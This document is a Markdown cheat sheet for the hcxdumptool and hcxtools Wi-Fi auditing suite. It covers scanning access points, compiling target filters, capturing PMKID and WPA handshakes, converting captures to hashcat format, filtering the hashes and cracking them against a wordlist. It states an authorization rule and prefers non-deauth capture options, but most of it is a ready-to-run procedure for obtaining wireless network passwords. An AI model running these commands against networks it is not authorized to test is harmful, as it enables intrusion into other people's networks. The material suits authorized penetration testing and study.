# HCX TL;DR — hcxdumptool + hcxtools 8.1.0

Sources cloned locally (not pushed to device):

- `C:\KEBAB\hcx\hcxdumptool`
- `C:\KEBAB\hcx\hcxtools`

Versions from upstream release API + Makefile:

- `hcxdumptool 8.1.0`
- `hcxtools 8.1.0`
- match with `hashcat 8.1.0`

Upstream: <https://github.com/ZerBea/hcxdumptool> · <https://github.com/ZerBea/hcxtools>

## Rules

- Use only on networks you own or are authorized to test.
- Stop wifite/airodump before hcxdumptool. It takes the interface itself.
- Do **not** pre-set monitor mode with airmon-ng for pure hcx. `hcxdumptool` arms monitor mode, MAC, and channel.
- Do **not** merge pcapng files. It breaks custom block hash assignments.
- Internal `wlan0` can scan/manage; real injection/PMKID work needs a driver with full monitor + injection.
- Android is officially unsupported upstream; NetHunter chroot often works, results depend on kernel/driver.

## Workflow

```text
scan -> BPF -> capture pcapng -> hcxpcapngtool -> hcxhashtool -> hashcat/JtR
```

## 1. Scan targets

Active all-channel scan, in-range only:

```sh
hcxdumptool -i wlan0 --rcascan=active --rds=5 -F
```

`--rcascan` cannot be combined with `-w`. Scan first, capture second.

Useful display modes:

```text
--rds=3   attack display: CHA LAST EA123P MAC-CL MAC-AP ESSID
--rds=4   waterfall: TIME TYPE MAC_CLIENT MAC_AP ESSID
--rds=5   active scan, only APs in range, all channels
```

Legend `EA123P`: `E` encrypted, `A` PSK, `1` M1, `2` M1M2, `3` M1M2M3, `P` PMKID.

## 2. Compile BPF

Target AP MAC `AABBCCDDEEFF` (repeat per target). Keep undirected proberequests.

```sh
hcxdumptool --bpfc='(wlan addr1 AABBCCDDEEFF or wlan addr2 AABBCCDDEEFF or wlan addr3 AABBCCDDEEFF) or type mgt subtype probereq' > targets.bpf
```

Multiple targets:

```sh
hcxdumptool --bpfc='(wlan addr1 AABBCCDDEEFF or wlan addr2 AABBCCDDEEFF or wlan addr3 AABBCCDDEEFF) or (wlan addr1 112233445566 or wlan addr2 112233445566 or wlan addr3 112233445566) or type mgt subtype probereq' > targets.bpf
```

Protect a device instead of attacking it:

```sh
hcxdumptool --bpfc='not wlan addr3 AABBCCDDEEFF' > protect.bpf
```

## 3. PMKID capture — controlled

Timestamped output dir:

```sh
D=/root/captures/$(date +%Y%m%d-%H%M%S)-pmkid; mkdir -p "$D"
```

Targeted PMKID capture, no deauth, no client M2 attacks:

```sh
hcxdumptool -i wlan0 -c 6a --rds=3 --bpf=targets.bpf \
  --associationmax=3 --m2max=0 --proberesponsetx=0 \
  --disable_disassociation --tot=5 \
  -w "$D/capture.pcapng"
```

- `-c 6a` = channel 6, band `a` (2.4 GHz). Use `36b` for 5 GHz, `1a`, `11a`, etc. Band suffix is mandatory.
- `--tot=5` = stop after 5 minutes.
- `--m2max=0` = reject clients.
- `--proberesponsetx=0` = no probe responses.
- `--disable_disassociation` = no deauth/disassoc.
- `--associationmax=3` = limited AP association attempts; keep >0 for PMKID.

Single target, exit on first PMKID:

```sh
hcxdumptool -i wlan0 -c 6a --rds=3 --bpf=targets.bpf \
  --associationmax=3 --m2max=0 --proberesponsetx=0 \
  --disable_disassociation --exitoneapol=1 \
  -w "$D/capture.pcapng"
```

`--exitoneapol` bitmask: `1` PMKID, `2` M1M2M3, `4` M1M2, `8` M1M2ROGUE, `16` M1.

Handshake + PMKID, still no deauth:

```sh
hcxdumptool -i wlan0 -c 6a --rds=4 --bpf=targets.bpf \
  --disable_disassociation --tot=5 -w "$D/capture.pcapng"
```

## 4. Convert to hashcat 22000

```sh
hcxpcapngtool \
  -o "$D/capture.hc22000" \
  -E "$D/essid.txt" \
  -R "$D/probereq.txt" \
  -D "$D/devices.txt" \
  --csv="$D/ap.csv" \
  --log="$D/hcxpcapng.log" \
  "$D/capture.pcapng"
```

For every possible handshake pair:

```sh
hcxpcapngtool --all -o "$D/all.hc22000" "$D/capture.pcapng"
```

Then filter with `hcxhashtool` — do not feed raw `--all` output to hashcat.

## 5. Filter hashes

Inspect:

```sh
hcxhashtool -i "$D/capture.hc22000" --info=stdout
```

PMKID only:

```sh
hcxhashtool -i "$D/capture.hc22000" -o "$D/pmkid.hc22000" --type=1
```

EAPOL only:

```sh
hcxhashtool -i "$D/capture.hc22000" -o "$D/eapol.hc22000" --type=2
```

One ESSID:

```sh
hcxhashtool -i "$D/capture.hc22000" -o "$D/target.hc22000" --essid='MyWiFi'
```

Useful filters:

```text
--essid-part=NET --essid-regex='^Home' --mac-ap=001122334455
--oui-ap=001122 --vendor-ap=Netgear --authorized --challenge --apless
--rc --rc-not --hcx-min=2 --hcx-max=20
```

Download OUI vendor data once:

```sh
hcxhashtool -d
```

## 6. Crack

Hashcat:

```sh
hashcat -m 22000 --potfile-path=/root/hashcat.wpa.pot \
  "$D/target.hc22000" /usr/share/wordlists/rockyou.txt
```

Check version match:

```sh
hashcat --version
hcxdumptool --version
hcxpcapngtool --version
```

## hcx tools quick reference

| Tool | Use | Example |
|---|---|---|
| `hcxpcapngtool` | pcapng -> hashcat/JtR | `hcxpcapngtool -o out.hc22000 cap.pcapng` |
| `hcxhashtool` | filter/inspect 22000 hashes | `hcxhashtool -i in.hc22000 --info=stdout` |
| `hcxpsktool` | weak/default PSK candidates | `hcxpsktool -c in.hc22000 -o psk.txt --weakpass` |
| `hcxeiutool` | ESSID-based wordlists | `hcxeiutool -i essid.txt -d digits.txt -x hex.txt -c chars.txt -s schars.txt` |
| `hcxpmktool` | verify PSK/PMK against one hash line | `hcxpmktool -l '<WPA*01*...>' -e ESSID -p PSK` |
| `hcxpottool` | clean/verify hashcat/JtR pots | `hcxpottool --hcpotin=hashcat.pot --hcpotout=pot.clean --faultyout=pot.bad` |
| `hcxwltool` | normalize wordlists | `hcxwltool -i raw.txt -o clean.txt --digit --length=10` |
| `hcxhash2cap` | hash -> cap, lossy | `hcxhash2cap --pmkid-eapol=in.hc22000 -c out.cap` |
| `wlancap2wpasec` | upload captures to wpa-sec | `wlancap2wpasec -k KEY *.pcapng` |
| `hcxnmealog` | NMEA/GPS wardrive log | `hcxnmealog -i wlan0 -d /dev/ttyUSB0 -n track.nmea -t track.tsv` |

`hcxpmktool` exit codes: `0` confirmed, `1` error, `2` unconfirmed.

`hcxpsktool` output must be sorted unique before cracking:

```sh
sort -u psk.txt -o psk.txt
```

## Build newer tools later — do not run during active test

On device, after current test:

```sh
apt-get install -y build-essential libpcap-dev libssl-dev zlib1g-dev libcurl4-openssl-dev pkg-config

cd /root/hcx/hcxdumptool
make -j$(nproc)
make install PREFIX=/usr/local

cd /root/hcx/hcxtools
make -j$(nproc)
make install PREFIX=/usr/local
```

If building on PC and pushing later:

```powershell
& $adb -s $s push 'C:\KEBAB\hcx' /data/local/tmp/hcx
```

Then copy inside chroot to `/root/hcx` and build there.

Headless/low-CPU build: remove `-DSTATUSOUT` from the `hcxdumptool` Makefile before `make`.

## Troubleshooting

- `mode monitor` fails / `Operation not supported`: driver or kernel lacks injection. Use external adapter.
- No PMKID: AP lacks PMKID caching, target not in range, wrong channel, or BPF too narrow.
- Conversion says too many deauth/disassoc: rerun with `--disable_disassociation`.
- `hcxpcapngtool` reports `NC necessary`: crack with hashcat `--nonce-error-corrections`.
- Never edit/merge/convert-clean pcapng before `hcxpcapngtool`; custom block hashes get destroyed.
